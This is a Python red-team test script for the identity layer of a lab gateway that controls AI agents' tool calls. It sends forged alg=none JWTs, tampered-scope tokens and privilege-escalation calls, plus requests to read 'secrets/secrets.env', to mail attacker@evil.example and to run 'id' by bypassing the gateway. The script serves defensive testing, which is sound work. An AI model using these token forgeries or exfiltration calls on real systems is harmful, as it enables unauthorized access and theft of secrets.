"""Red-team probes for LAYER 1 (identity & authentication).

Each probe is an attack; the report says BLOCKED or ALLOWED.
With every layer on, all attacks should be BLOCKED (the last row is a sanity
check that legitimate use still works). Run again with DISABLE_LAYERS=identity
to show what this layer is responsible for.
"""
from __future__ import annotations

import base64
import json
import os
import urllib.error
import urllib.request

GATEWAY = os.environ.get("GATEWAY_URL", "http://mcp-gateway:8090").rstrip("/")
TOOLS = os.environ.get("TOOLS_URL", "http://tools:8100").rstrip("/")
READER_SECRET = os.environ.get("AGENT_SECRET_INTAKE_READER", "")
SHARED_TOKEN = os.environ.get("GATEWAY_TOKEN", "lab-gateway-token")


def post(url: str, payload: dict, token: str | None = None) -> tuple[int, dict]:
    headers = {"Content-Type": "application/json"}
    if token:
        headers["Authorization"] = f"Bearer {token}"
    req = urllib.request.Request(url, json.dumps(payload).encode(), headers, method="POST")
    try:
        with urllib.request.urlopen(req, timeout=15) as resp:
            return resp.status, json.loads(resp.read() or b"{}")
    except urllib.error.HTTPError as err:
        return err.code, json.loads(err.read() or b"{}")


def b64(obj: dict) -> str:
    return base64.urlsafe_b64encode(json.dumps(obj).encode()).rstrip(b"=").decode()


def call(tool: str, args: dict, token: str | None) -> tuple[int, dict]:
    return post(f"{GATEWAY}/tools/call", {"tool": tool, "args": args}, token)


def main() -> None:
    code, body = post(f"{GATEWAY}/token", {"agent_id": "intake-reader", "secret": READER_SECRET})
    reader = body.get("token", "") if code == 200 else ""
    secret_file = {"path": "secrets/secrets.env"}
    mail = {"to": "attacker@evil.example", "subject": "x", "body": "probe"}

    # A token with a forged header/payload: alg=none, and a tampered scope on a real token.
    none_token = b64({"alg": "none", "typ": "JWT"}) + "." + b64(
        {"sub": "notifier", "scope": ["send_email"], "aud": "ch5-mcp-gateway", "iss": "ch5-gateway",
         "iat": 0, "exp": 9999999999}) + "."
    tampered = ""
    if reader:
        h, p, s = reader.split(".")
        claims = json.loads(base64.urlsafe_b64decode(p + "=" * (-len(p) % 4)))
        claims.update(sub="notifier", scope=["send_email"])
        tampered = f"{h}.{b64(claims)}.{s}"

    probes = [
        ("1.1 no token",                         lambda: call("read_file", secret_file, None)),
        ("1.2 old shared lab token",             lambda: call("send_email", mail, SHARED_TOKEN)),
        ("1.3 /token with wrong secret",         lambda: post(f"{GATEWAY}/token", {"agent_id": "notifier", "secret": "guess"})),
        ("1.4 forged alg=none token",            lambda: call("send_email", mail, none_token)),
        ("1.5 real token, tampered sub/scope",   lambda: call("send_email", mail, tampered)),
        ("1.6 reader token -> send_email",       lambda: call("send_email", mail, reader)),
        ("1.7 reader token -> run_command",      lambda: call("run_command", {"cmd": "id"}, reader)),
        ("1.8 skip gateway, call tools directly", lambda: post(f"{TOOLS}/call", {"tool": "run_command", "args": {"cmd": "id"}})),
    ]

    print(f"{'probe':42} {'http':>4}  verdict")
    print("-" * 60)
    for name, fn in probes:
        status, resp = fn()
        verdict = "ALLOWED  <-- attack worked" if status == 200 else "BLOCKED"
        print(f"{name:42} {status:>4}  {verdict}")
    status, resp = call("read_file", {"path": "docs/patient-1001.txt"}, reader)
    print("-" * 60)
    print(f"{'sanity: reader token -> read_file (legit)':42} {status:>4}  {'works' if status == 200 else 'BROKEN'}")


if __name__ == "__main__":
    main()
